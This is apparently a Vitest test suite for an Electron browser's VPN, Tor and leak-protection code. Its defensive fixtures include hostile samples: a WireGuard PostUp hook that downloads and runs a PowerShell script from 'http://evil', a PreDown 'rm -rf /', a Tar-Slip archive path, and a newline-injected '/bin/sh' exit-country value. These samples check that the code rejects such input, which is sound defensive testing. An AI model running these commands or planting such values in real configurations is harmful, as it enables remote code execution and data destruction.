import { spawn } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import zlib from "node:zlib";
import { afterEach, describe, expect, it, vi } from "vitest";

const { configureHostResolverMock } = vi.hoisted(() => ({
  configureHostResolverMock: vi.fn(),
}));

vi.mock("electron", () => ({
  app: {
    getPath: () => os.tmpdir(),
    configureHostResolver: configureHostResolverMock,
  },
  session: {
    fromPartition: vi.fn(() => ({})),
  },
  desktopCapturer: { getSources: vi.fn(async () => []) },
  safeStorage: {
    isEncryptionAvailable: () => true,
    encryptString: (s: string) => Buffer.from(`enc:${s}`, "utf8"),
    decryptString: (b: Buffer) => {
      const str = b.toString("utf8");
      if (!str.startsWith("enc:")) throw new Error("corrupt");
      return str.slice(4);
    },
  },
}));

import { AdblockEngine } from "../electron/main/browser/adblockEngine";
import {
  applyGlobalDohConfig,
  applyWorkspaceProxy,
  resolveDohHostResolverConfig,
} from "../electron/main/browser/sessionManager";
import {
  applyOnionHeaderHygiene,
  buildTunnelProxyConfig,
  enforceWebRtcPrivacyPolicy,
  KillSwitchRegistry,
  LoopbackProxyAuthRegistry,
} from "../electron/main/network/leakGuard";
import {
  extractTarGzBuffer,
  SidecarInstaller,
  verifySha256,
} from "../electron/main/network/sidecarInstaller";
import {
  normalizeExitCountry,
  parseTorBootstrapLine,
  renderTorrc,
  sendTorControlCommand,
} from "../electron/main/network/torController";
import { allocateLoopbackPort, VpnManager } from "../electron/main/network/vpnManager";
import { VpnKeyStore } from "../electron/main/network/vpnKeyStore";
import {
  generateWireGuardKeyPair,
  registerAnonymousWarpProfile,
} from "../electron/main/network/warpRegistrar";
import {
  parseWireGuardConfig,
  renderWireproxyConfig,
} from "../electron/main/network/wireguardParser";
import type { Session } from "electron";
import type { WorkspaceNetworkConfig } from "../shared/types";

const tempDirs: string[] = [];
function makeTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "vizzard-vpn-test-"));
  tempDirs.push(dir);
  return dir;
}

/**
 * Builds a valid USTAR TAR archive in memory for testing `.tar.gz` extraction & Tar-Slip protection.
 */
function buildUstarTarGz(entries: Array<{ name: string; content: Buffer }>): Buffer {
  const blocks: Buffer[] = [];
  for (const entry of entries) {
    const header = Buffer.alloc(512, 0);
    header.write(entry.name.slice(0, 99), 0, "utf8");
    header.write("0000755\0", 100, "ascii");
    header.write("0000000\0", 108, "ascii");
    header.write("0000000\0", 116, "ascii");
    header.write(`${entry.content.length.toString(8).padStart(11, "0")}\0`, 124, "ascii");
    header.write("00000000000\0", 136, "ascii");
    header.write("        ", 148, "ascii");
    header.write("0", 156, "ascii");
    header.write("ustar", 257, "ascii");
    header.write("00", 263, "ascii");
    let chksum = 0;
    for (let i = 0; i < 512; i += 1) chksum += header[i];
    header.write(`${chksum.toString(8).padStart(6, "0")}\0 `, 148, "ascii");
    blocks.push(header);

    if (entry.content.length > 0) {
      const paddedLen = Math.ceil(entry.content.length / 512) * 512;
      const body = Buffer.alloc(paddedLen, 0);
      entry.content.copy(body);
      blocks.push(body);
    }
  }
  blocks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(blocks));
}

function createMockSession() {
  let beforeRequestHandler:
    | ((details: Record<string, unknown>, cb: (res: Record<string, unknown>) => void) => void)
    | null = null;
  let lastProxyConfig: Record<string, unknown> | null = null;

  const ses = {
    webRequest: {
      onBeforeRequest: (fn: typeof beforeRequestHandler) => {
        beforeRequestHandler = fn;
      },
      onHeadersReceived: () => {},
    },
    setProxy: vi.fn(async (cfg: Record<string, unknown>) => {
      lastProxyConfig = cfg;
    }),
    resolveProxy: vi.fn(async () => {
      if (lastProxyConfig?.mode === "fixed_servers" && typeof lastProxyConfig.proxyRules === "string") {
        return lastProxyConfig.proxyRules.replace("socks5://", "SOCKS5 ").replace(/\/$/, "");
      }
      return "DIRECT";
    }),
    fetch: vi.fn(async () => ({
      ok: true,
      text: async () => "ip=198.51.100.42\nloc=NL\nwarp=on\n",
    })),
    fireRequest(details: Record<string, unknown>) {
      const cb = vi.fn();
      beforeRequestHandler!(details, cb);
      return cb.mock.calls[0]?.[0] as Record<string, unknown>;
    },
    getLastProxyConfig: () => lastProxyConfig,
  };

  return ses;
}

afterEach(() => {
  configureHostResolverMock.mockClear();
  while (tempDirs.length > 0) {
    fs.rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe("Phase 1-4 Privacy VPN, Anonymity & Leak Hardening", () => {
  it("Phase 1: enforces fail-closed Kill Switch across all request types even with Adblock off", () => {
    const dir = makeTempDir();
    const adblock = new AdblockEngine({
      enabled: false, // Kill switch MUST still block even when adblock is turned off
      initialBlockedTotal: 0,
      exceptedSites: [],
      dataDir: dir,
      deferHeavyLoad: true,
      onChanged: vi.fn(),
    });
    const killSwitch = new KillSwitchRegistry();
    killSwitch.registerShellWebContents(1);
    adblock.setKillSwitchGuard((s, d) => killSwitch.shouldBlockRequest(s, d));

    const mockSes = createMockSession();
    adblock.attachToSession(mockSes as unknown as Session, 1);

    // Disarmed: normal navigation allowed
    expect(
      mockSes.fireRequest({
        webContentsId: 50,
        url: "https://example.com/",
        resourceType: "mainFrame",
      }),
    ).toEqual({ cancel: false });

    // Armed: mainFrame, subFrame, XHR, WebSocket, and SSRF localhost probes MUST cancel
    killSwitch.setEngaged(mockSes as unknown as Session, true);
    for (const url of [
      "https://example.com/",
      "http://1.1.1.1/cdn-cgi/trace",
      "wss://stream.example.com/socket",
      "http://127.0.0.1:8080/local-probe",
    ]) {
      expect(
        mockSes.fireRequest({ webContentsId: 50, url, resourceType: "mainFrame" }),
      ).toEqual({ cancel: true });
    }
    expect(killSwitch.getBlockedCount(mockSes as unknown as Session)).toBe(4);

    // Internal browser schemes & shell UI chrome stay permitted so reconnect banner works
    expect(
      mockSes.fireRequest({ webContentsId: 50, url: "vizzard://newtab", resourceType: "mainFrame" }),
    ).toEqual({ cancel: false });
    expect(
      mockSes.fireRequest({ webContentsId: 1, url: "https://icon.test/a.png", resourceType: "image" }),
    ).toEqual({ cancel: false });
  });

  it("Phase 1: prevents WebRTC UDP leaks, DNS direct-DoH leaks, and external proxy-auth leaks", async () => {
    const wc = {
      isDestroyed: () => false,
      setWebRTCIPHandlingPolicy: vi.fn(),
    };
    enforceWebRtcPrivacyPolicy(wc, true);
    expect(wc.setWebRTCIPHandlingPolicy).toHaveBeenCalledWith("disable_non_proxied_udp");
    enforceWebRtcPrivacyPolicy(wc, false);
    expect(wc.setWebRTCIPHandlingPolicy).toHaveBeenCalledWith("default");

    // DoH must switch off when tunnel/onion mode is active so hostnames resolve strictly over SOCKS5
    const torDoh = resolveDohHostResolverConfig({
      proxyMode: "direct",
      dohPreset: "cloudflare",
      vpnMode: "tor",
    });
    expect(torDoh).toEqual({
      enableBuiltInResolver: false,
      secureDnsMode: "off",
      secureDnsServers: [],
    });
    applyGlobalDohConfig({ proxyMode: "direct", dohPreset: "cloudflare", vpnMode: "warp" });
    expect(configureHostResolverMock).toHaveBeenCalledWith({
      enableBuiltInResolver: false,
      secureDnsMode: "off",
      secureDnsServers: [],
    });

    // Fail-closed proxy: never revert a tunnel workspace back to "direct"
    const ses = createMockSession();
    await applyWorkspaceProxy(ses as unknown as Session, {
      proxyMode: "direct",
      dohPreset: "system",
      vpnMode: "tor",
    });
    expect(ses.setProxy).not.toHaveBeenCalled();
    await applyWorkspaceProxy(
      ses as unknown as Session,
      { proxyMode: "direct", dohPreset: "system", vpnMode: "tor" },
      44123,
    );
    expect(ses.setProxy).toHaveBeenCalledWith({
      mode: "fixed_servers",
      proxyRules: "socks5://127.0.0.1:44123",
      proxyBypassRules: "<-loopback>",
    });

    // LoopbackProxyAuthRegistry must NEVER send creds to non-loopback or wrong ports
    const authReg = new LoopbackProxyAuthRegistry();
    authReg.register({ port: 44123, username: "u1", password: "p1" });

    const cbAllowed = vi.fn();
    const ev1 = { preventDefault: vi.fn() } as never;
    expect(
      authReg.handleAppLogin(ev1, { isProxy: true, host: "127.0.0.1", port: 44123 }, cbAllowed),
    ).toBe(true);
    expect(cbAllowed).toHaveBeenCalledWith("u1", "p1");

    for (const evilChallenge of [
      { isProxy: true, host: "evil.attacker.com", port: 44123 },
      { isProxy: false, host: "127.0.0.1", port: 44123 },
      { isProxy: true, host: "127.0.0.1", port: 9999 },
    ]) {
      const cbDenied = vi.fn();
      const evDenied = { preventDefault: vi.fn() } as never;
      expect(authReg.handleAppLogin(evDenied, evilChallenge, cbDenied)).toBe(false);
      expect(cbDenied).not.toHaveBeenCalled();
    }

    // Onion HTTP header hygiene
    const sanitizedHeaders = applyOnionHeaderHygiene(
      {
        "Accept-Language": "en-IN,hi;q=0.9",
        "X-Client-Data": "track-me",
        "Save-Data": "on",
        Authorization: "Bearer keep-me",
      },
      "tor",
    );
    expect(sanitizedHeaders).toEqual({
      "Accept-Language": "en-US,en;q=0.9",
      Authorization: "Bearer keep-me",
      "Sec-GPC": "1",
    });
    expect(applyOnionHeaderHygiene({ "Accept-Language": "en-IN" }, "off")).toBeNull();
  });

  it("Phase 2: strips WireGuard shell-execution hooks, validates keys, and encrypts stored profiles", () => {
    const keys = generateWireGuardKeyPair();
    const peerKeys = generateWireGuardKeyPair();
    const maliciousConf = [
      "[Interface]",
      `PrivateKey = ${keys.privateKey}`,
      "Address = 10.2.0.2/32",
      "DNS = 10.2.0.1",
      "PostUp = powershell -Command Invoke-WebRequest http://evil/rce.ps1 | iex",
      "PreDown = rm -rf /",
      "Table = off",
      "[Peer]",
      `PublicKey = ${peerKeys.publicKey}`,
      "Endpoint = nl-free-1.protonvpn.net:51820",
      "AllowedIPs = 0.0.0.0/0, ::/0",
    ].join("\n");

    const parsed = parseWireGuardConfig(maliciousConf);
    expect(parsed.strippedDangerousDirectives).toEqual(["PostUp", "PreDown", "Table"]);
    expect(parsed.endpointHost).toBe("nl-free-1.protonvpn.net");
    expect(parsed.endpointPort).toBe(51820);

    const wpConf = renderWireproxyConfig(parsed, {
      socksPort: 50123,
      socksUsername: "vz_user",
      socksPassword: "vz_secret_password",
    });
    expect(wpConf).toContain("BindAddress = 127.0.0.1:50123");
    expect(wpConf).toContain("Username = vz_user");
    expect(wpConf).not.toMatch(/PostUp|PreDown|powershell/i);

    // Malformed keys or ports must throw cleanly
    expect(() => parseWireGuardConfig("[Interface]\nPrivateKey = badkey")).toThrow();
    expect(() =>
      parseWireGuardConfig(maliciousConf.replace("nl-free-1.protonvpn.net:51820", "bad host:99999")),
    ).toThrow();

    // Encrypted VpnKeyStore never leaks PrivateKey over listProfiles()
    const dir = makeTempDir();
    const keyStore = new VpnKeyStore(dir);
    const saved = keyStore.saveProfile({
      name: "Proton Free NL",
      backend: "wireguard",
      rawConfig: maliciousConf,
    });
    expect(saved.strippedDirectives).toEqual(["PostUp", "PreDown", "Table"]);
    expect(JSON.stringify(keyStore.listProfiles())).not.toContain(keys.privateKey);
    const rawDisk = fs.readFileSync(path.join(dir, "vizzard-vpn-profiles.json"), "utf8");
    expect(rawDisk).not.toContain(`"privateKey":"${keys.privateKey}"`);
    expect(keyStore.getDecryptedParsedConfig(saved.profile.id)?.privateKey).toBe(keys.privateKey);
  });

  it("Phase 2: verifies SHA-256 checksums and blocks Tar-Slip path traversal during sidecar install", async () => {
    const dir = makeTempDir();
    const goodBin = Buffer.from("fake-wireproxy-binary-content");
    const goodTarGz = buildUstarTarGz([{ name: "wireproxy.exe", content: goodBin }]);
    const goodSha = crypto.createHash("sha256").update(goodTarGz).digest("hex");
    expect(verifySha256(goodTarGz, goodSha)).toBe(true);
    expect(verifySha256(goodTarGz, "0".repeat(64))).toBe(false);

    // Reject path traversal archive
    const evilTarGz = buildUstarTarGz([{ name: "../../System32/pwn.exe", content: goodBin }]);
    expect(() => extractTarGzBuffer(evilTarGz, path.join(dir, "out"))).toThrow(/traversal|Unsafe/i);

    // SidecarInstaller refuses corrupted hash
    const tamperedInstaller = new SidecarInstaller({
      tunnelsDir: dir,
      platformArchKey: "win32-x64",
      fetchFn: vi.fn(async () => new Response(Buffer.from("corrupted-bytes"), { status: 200 })) as unknown as typeof fetch,
    });
    await expect(tamperedInstaller.ensureBinary("wireproxy")).rejects.toThrow(/SHA-256 checksum mismatch/);
  });

  it("Phase 3: generates real X25519 keys, registers anonymous WARP profiles, and handles HTTP 429 cleanly", async () => {
    const peerKeys = generateWireGuardKeyPair();
    const mockFetch = vi.fn(async (_url: string, init?: RequestInit) => {
      const sent = JSON.parse(String(init?.body || "{}"));
      expect(sent.key).toMatch(/^[A-Za-z0-9+/]{43}=$/);
      return new Response(
        JSON.stringify({
          id: "warp-dev-123",
          config: {
            interface: { addresses: { v4: "172.16.0.99", v6: "2606:4700:110::2" } },
            peers: [
              {
                public_key: peerKeys.publicKey,
                endpoint: { v4: "162.159.193.1:2408" },
              },
            ],
          },
        }),
        { status: 200 },
      );
    });

    const reg = await registerAnonymousWarpProfile({ fetchFn: mockFetch as unknown as typeof fetch });
    expect(reg.deviceId).toBe("warp-dev-123");
    const parsed = parseWireGuardConfig(reg.rawWireGuardConfig);
    expect(parsed.endpoint).toBe("162.159.193.1:2408");
    expect(parsed.addresses).toEqual(["172.16.0.99/32", "2606:4700:110::2/128"]);

    const rateLimitedFetch = vi.fn(async () => new Response("rate limited", { status: 429 }));
    await expect(
      registerAnonymousWarpProfile({ fetchFn: rateLimitedFetch as unknown as typeof fetch }),
    ).rejects.toThrow(/rate-limited/i);
  });

  it("Phase 4: renders hardened torrc, blocks exit country injection, and sends Cookie-Authenticated SIGNAL NEWNYM over real TCP", async () => {
    expect(normalizeExitCountry("nl")).toBe("nl");
    expect(normalizeExitCountry("us\nExec /bin/sh")).toBeUndefined();
    expect(parseTorBootstrapLine("Dec 04 22:00:00 [notice] Bootstrapped 85% (ap_conn_done)")).toBe(85);

    const dir = makeTempDir();
    const torrc = renderTorrc({
      socksPort: 51111,
      socksUsername: "vz_tor",
      socksPassword: "secret",
      controlPort: 51112,
      dataDir: path.join(dir, "data"),
      cookieAuthFile: path.join(dir, "cookie"),
      exitCountry: "ch",
    });
    expect(torrc).toContain("SocksPort 127.0.0.1:51111 IsolateSOCKSAuth");
    expect(torrc).toContain("DNSPort 0");
    expect(torrc).toContain("ExitNodes {ch}");
    expect(torrc).toContain("StrictNodes 1");

    // Spin up real local TCP loopback ControlPort server to test CookieAuthentication + SIGNAL NEWNYM
    const cookiePath = path.join(dir, "control_auth_cookie");
    const secretCookie = crypto.randomBytes(32);
    fs.writeFileSync(cookiePath, secretCookie);

    const receivedCmds: string[] = [];
    const server = net.createServer((socket) => {
      let buf = "";
      socket.on("data", (chunk) => {
        buf += chunk.toString("utf8");
        const lines = buf.split("\r\n");
        buf = lines.pop() ?? "";
        for (const line of lines) {
          if (!line) continue;
          receivedCmds.push(line);
          if (line === `AUTHENTICATE ${secretCookie.toString("hex")}`) {
            socket.write("250 OK\r\n");
          } else if (line === "SIGNAL NEWNYM") {
            socket.write("250 OK\r\n");
          } else if (line === "QUIT") {
            socket.end("250 closing connection\r\n");
          } else {
            socket.write("515 Bad command\r\n");
          }
        }
      });
    });

    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
    const addr = server.address() as net.AddressInfo;

    try {
      const resp = await sendTorControlCommand({
        controlPort: addr.port,
        cookieFile: cookiePath,
        command: "SIGNAL NEWNYM",
      });
      expect(resp).toBe("250 OK");
      expect(receivedCmds).toContain(`AUTHENTICATE ${secretCookie.toString("hex")}`);
      expect(receivedCmds).toContain("SIGNAL NEWNYM");
    } finally {
      server.close();
    }
  });

  it("Phase 4 E2E: spawns real local tunnel daemon, isolates workspaces, runs leak checks, and engages fail-closed Kill Switch on daemon crash", async () => {
    const dir = makeTempDir();
    const tunnelsDir = path.join(dir, "tunnels");
    fs.mkdirSync(path.join(tunnelsDir, "wireproxy"), { recursive: true });

    // Create a cross-platform mock wireproxy launcher using Node that parses `-c <conf>`,
    // binds the exact 127.0.0.1:<port> from `BindAddress`, and stays alive until killed.
    const fakeScriptPath = path.join(dir, "fake-wireproxy.cjs");
    fs.writeFileSync(
      fakeScriptPath,
      [
        'const fs = require("fs");',
        'const net = require("net");',
        'const confIdx = process.argv.indexOf("-c");',
        'const conf = fs.readFileSync(process.argv[confIdx + 1], "utf8");',
        'const m = conf.match(/BindAddress\\s*=\\s*127\\.0\\.0\\.1:(\\d+)/);',
        'const port = Number(m[1]);',
        'const srv = net.createServer((s) => s.end());',
        'srv.listen(port, "127.0.0.1");',
        'setInterval(() => {}, 1000);',
      ].join("\n"),
    );

    const exeName = process.platform === "win32" ? "wireproxy.exe" : "wireproxy";
    const dummyBin = path.join(tunnelsDir, "wireproxy", exeName);
    fs.writeFileSync(dummyBin, "placeholder");

    const wsPrivacySes = createMockSession();
    const wsDirectSes = createMockSession();
    const adblock = new AdblockEngine({
      enabled: false,
      initialBlockedTotal: 0,
      exceptedSites: [],
      dataDir: dir,
      deferHeavyLoad: true,
      onChanged: vi.fn(),
    });
    adblock.attachToSession(wsPrivacySes as unknown as Session, 999);
    adblock.attachToSession(wsDirectSes as unknown as Session, 999);

    const netConfigs: Record<string, WorkspaceNetworkConfig> = {
      "ws-privacy": { proxyMode: "direct", dohPreset: "system" },
      "ws-direct": { proxyMode: "direct", dohPreset: "system" },
    };
    const webrtcCalls: Array<{ wsId: string; strict: boolean }> = [];

    const vpn = new VpnManager({
      dataDir: dir,
      tunnelsDir,
      resolveSession: (wsId) =>
        wsId === "ws-privacy"
          ? (wsPrivacySes as unknown as Session)
          : (wsDirectSes as unknown as Session),
      getActiveWorkspaceId: () => "ws-privacy",
      getNetworkConfig: (wsId) => netConfigs[wsId],
      updateNetworkConfig: (wsId, patch) => {
        netConfigs[wsId] = { ...netConfigs[wsId], ...patch };
      },
      applySessionNetwork: async (wsId, cfg) => {
        const ses = wsId === "ws-privacy" ? wsPrivacySes : wsDirectSes;
        const socksPort = vpn.getWorkspaceStatus(wsId).localSocksPort;
        await applyWorkspaceProxy(ses as unknown as Session, cfg, socksPort);
        applyGlobalDohConfig(cfg);
      },
      applyWebRtcStrictForWorkspace: (wsId, strict) => {
        webrtcCalls.push({ wsId, strict });
      },
      getAutoTorInIncognito: () => false,
      onStateChanged: vi.fn(),
      spawnFn: ((_bin: string, args: string[], spawnOpts: Record<string, unknown>) =>
        spawn(process.execPath, [fakeScriptPath, ...args], spawnOpts as never)) as unknown as typeof spawn,
    });

    adblock.setKillSwitchGuard((s, d) => vpn.killSwitch.shouldBlockRequest(s, d));

    const keys = generateWireGuardKeyPair();
    const peerKeys = generateWireGuardKeyPair();
    const { profile } = vpn.importWireGuardProfile(
      [
        "[Interface]",
        `PrivateKey = ${keys.privateKey}`,
        "Address = 10.9.0.2/32",
        "[Peer]",
        `PublicKey = ${peerKeys.publicKey}`,
        "Endpoint = 203.0.113.10:51820",
      ].join("\n"),
      "Privacy Node",
    );

    const connected = await vpn.connectWorkspace("ws-privacy", {
      mode: "wireguard",
      profileId: profile.id,
      killSwitch: true,
      webrtcStrict: true,
    });

    expect(connected.phase).toBe("connected");
    expect(connected.localSocksPort).toBeGreaterThan(1024);
    expect(wsPrivacySes.getLastProxyConfig()).toEqual(buildTunnelProxyConfig(connected.localSocksPort!));
    // Workspace B remains untouched/isolated!
    expect(wsDirectSes.getLastProxyConfig()).toBeNull();
    expect(webrtcCalls).toContainEqual({ wsId: "ws-privacy", strict: true });

    // Leak verification passes while tunnel is healthy
    const report = await vpn.checkWorkspaceLeaks("ws-privacy");
    expect(report.passed).toBe(true);
    expect(report.exitIp).toBe("198.51.100.42");
    expect(report.country).toBe("NL");
    expect(report.proxyActive).toBe(true);
    expect(report.dnsIsolated).toBe(true);
    expect(report.webrtcStrict).toBe(true);
    // Chromium's SOCKS5 client uses No-Auth (0x00), so wireproxy/tor bind strictly to 127.0.0.1
    // without RFC 1929 verification; loopbackAuthActive must honestly report false (no false positive).
    expect(report.loopbackAuthActive).toBe(false);

    // Simulate sudden tunnel daemon crash (SIGKILL) -> Kill Switch MUST immediately block traffic!
    const runtimeMap = (vpn as unknown as { activeTunnels: Map<string, { child: { kill: (sig?: string) => void } }> }).activeTunnels;
    runtimeMap.get("ws-privacy")?.child?.kill("SIGKILL");

    await new Promise<void>((resolve) => {
      const deadline = Date.now() + 4000;
      const poll = () => {
        if (vpn.getWorkspaceStatus("ws-privacy").phase === "kill-switch-blocked" || Date.now() > deadline) {
          resolve();
          return;
        }
        setTimeout(poll, 40);
      };
      poll();
    });

    expect(vpn.getWorkspaceStatus("ws-privacy").phase).toBe("kill-switch-blocked");
    // Ensure proxy NEVER silently dropped back to "direct"
    expect(wsPrivacySes.getLastProxyConfig()).toEqual(buildTunnelProxyConfig(connected.localSocksPort!));
    // Ensure requests in ws-privacy are immediately cancelled while ws-direct still works
    expect(
      wsPrivacySes.fireRequest({
        webContentsId: 101,
        url: "https://icanhazip.com/",
        resourceType: "mainFrame",
      }),
    ).toEqual({ cancel: true });
    expect(
      wsDirectSes.fireRequest({
        webContentsId: 202,
        url: "https://icanhazip.com/",
        resourceType: "mainFrame",
      }),
    ).toEqual({ cancel: false });

    // Verify clean disconnect restores traffic cleanly
    await vpn.disconnectWorkspace("ws-privacy");
    expect(vpn.getWorkspaceStatus("ws-privacy").phase).toBe("disconnected");
    expect(
      wsPrivacySes.fireRequest({
        webContentsId: 101,
        url: "https://icanhazip.com/",
        resourceType: "mainFrame",
      }),
    ).toEqual({ cancel: false });

    await vpn.shutdownAll();
    const freePort = await allocateLoopbackPort();
    expect(freePort).toBeGreaterThan(0);
  });

  it("Phase 4 E2E Tor: parses live bootstrap progress, enforces circuit isolation, and rotates exit identity via SIGNAL NEWNYM", async () => {
    const dir = makeTempDir();
    const tunnelsDir = path.join(dir, "tunnels");
    fs.mkdirSync(path.join(tunnelsDir, "tor"), { recursive: true });

    const torBinName = process.platform === "win32" ? "tor.exe" : "tor";
    fs.writeFileSync(path.join(tunnelsDir, "tor", torBinName), "placeholder");

    // Fake Tor daemon: reads `-f torrc`, writes CookieAuthFile, binds ControlPort + SocksPort,
    // emits Tor bootstrap lines on stdout, and handles Cookie AUTHENTICATE + SIGNAL NEWNYM over TCP.
    const fakeTorScript = path.join(dir, "fake-tor.cjs");
    fs.writeFileSync(
      fakeTorScript,
      [
        'const fs = require("fs");',
        'const net = require("net");',
        'const crypto = require("crypto");',
        'const torrc = fs.readFileSync(process.argv[process.argv.indexOf("-f") + 1], "utf8");',
        'const socksPort = Number(torrc.match(/SocksPort 127\\.0\\.0\\.1:(\\d+)/)[1]);',
        'const ctrlPort = Number(torrc.match(/ControlPort 127\\.0\\.0\\.1:(\\d+)/)[1]);',
        'const rawCookie = torrc.match(/CookieAuthFile\\s+(.+)/)[1].trim();',
        'const cookieFile = rawCookie.startsWith("\\"") ? JSON.parse(rawCookie) : rawCookie;',
        'const cookie = crypto.randomBytes(32);',
        'fs.writeFileSync(cookieFile, cookie);',
        'const socksSrv = net.createServer((s) => s.end());',
        'socksSrv.listen(socksPort, "127.0.0.1");',
        'const ctrlSrv = net.createServer((socket) => {',
        '  let buf = "";',
        '  socket.on("data", (d) => {',
        '    buf += d.toString("utf8");',
        '    const lines = buf.split("\\r\\n");',
        '    buf = lines.pop() || "";',
        '    for (const line of lines) {',
        '      if (!line) continue;',
        '      if (line === "AUTHENTICATE " + cookie.toString("hex") || line === "SIGNAL NEWNYM") {',
        '        socket.write("250 OK\\r\\n");',
        '      } else if (line === "QUIT") {',
        '        socket.end("250 bye\\r\\n");',
        '      } else {',
        '        socket.write("515 Error\\r\\n");',
        '      }',
        '    }',
        '  });',
        '});',
        'ctrlSrv.listen(ctrlPort, "127.0.0.1", () => {',
        '  console.log("Bootstrapped 25% (loading_descriptors)");',
        '  console.log("Bootstrapped 75% (enough_dirinfo)");',
        '  console.log("Bootstrapped 100% (done): Done");',
        '});',
        'setInterval(() => {}, 1000);',
      ].join("\n"),
    );

    const incSes = createMockSession();
    const adblock = new AdblockEngine({
      enabled: true,
      initialBlockedTotal: 0,
      exceptedSites: [],
      dataDir: dir,
      deferHeavyLoad: true,
      onChanged: vi.fn(),
    });
    adblock.attachToSession(incSes as unknown as Session, 999);

    const configs: Record<string, WorkspaceNetworkConfig> = {};
    const vpn = new VpnManager({
      dataDir: dir,
      tunnelsDir,
      resolveSession: () => incSes as unknown as Session,
      getActiveWorkspaceId: () => "__incognito__",
      getNetworkConfig: (wsId) => configs[wsId],
      updateNetworkConfig: (wsId, patch) => {
        configs[wsId] = { ...(configs[wsId] ?? { proxyMode: "direct", dohPreset: "system" }), ...patch };
      },
      applySessionNetwork: async (wsId, cfg) => {
        await applyWorkspaceProxy(
          incSes as unknown as Session,
          cfg,
          vpn.getWorkspaceStatus(wsId).localSocksPort,
        );
        applyGlobalDohConfig(cfg);
      },
      applyWebRtcStrictForWorkspace: vi.fn(),
      getAutoTorInIncognito: () => true,
      onStateChanged: vi.fn(),
      spawnFn: ((_bin: string, args: string[], spawnOpts: Record<string, unknown>) =>
        spawn(process.execPath, [fakeTorScript, ...args], spawnOpts as never)) as unknown as typeof spawn,
    });
    adblock.setKillSwitchGuard((s, d) => vpn.killSwitch.shouldBlockRequest(s, d));

    const prevAllowUnattested = process.env.VIZZARD_ALLOW_UNATTESTED_SIDECARS;
    process.env.VIZZARD_ALLOW_UNATTESTED_SIDECARS = "1";
    try {
      const status = await vpn.connectWorkspace("__incognito__", {
        mode: "tor",
        exitCountry: "de",
        killSwitch: true,
        webrtcStrict: true,
      });
      expect(status.phase).toBe("connected");
      expect(status.bootstrapProgress).toBe(100);
      expect(status.exitLabel).toBe("Tor Onion (DE)");
      expect(status.circuitEpoch).toBe(1);

      const rotated = await vpn.rotateIdentity("__incognito__");
      expect(rotated.circuitEpoch).toBe(2);
    } finally {
      if (prevAllowUnattested === undefined) delete process.env.VIZZARD_ALLOW_UNATTESTED_SIDECARS;
      else process.env.VIZZARD_ALLOW_UNATTESTED_SIDECARS = prevAllowUnattested;
      await vpn.shutdownAll();
    }
  });
});
